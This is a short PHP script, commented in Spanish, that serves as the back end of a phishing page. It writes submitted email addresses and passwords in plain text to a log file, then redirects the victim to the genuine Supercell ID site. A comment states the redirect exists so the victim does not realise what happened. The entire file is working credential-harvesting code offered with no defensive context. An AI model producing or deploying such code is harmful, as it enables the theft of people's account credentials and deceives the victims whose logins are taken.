<?php
// Abre el archivo de log y añade los datos
$logFile = 'logs.txt';
$user = $_POST['email'];
$pass = $_POST['password'];

if (!empty($user) && !empty($pass)) {
    $data = "User: $user\nPass: $pass\n\n";
    file_put_contents($logFile, $data, FILE_APPEND);
}

// Redirige al usuario a la web real para que no se dé cuenta
header("Location: https://id.supercell.com");
exit();
?>
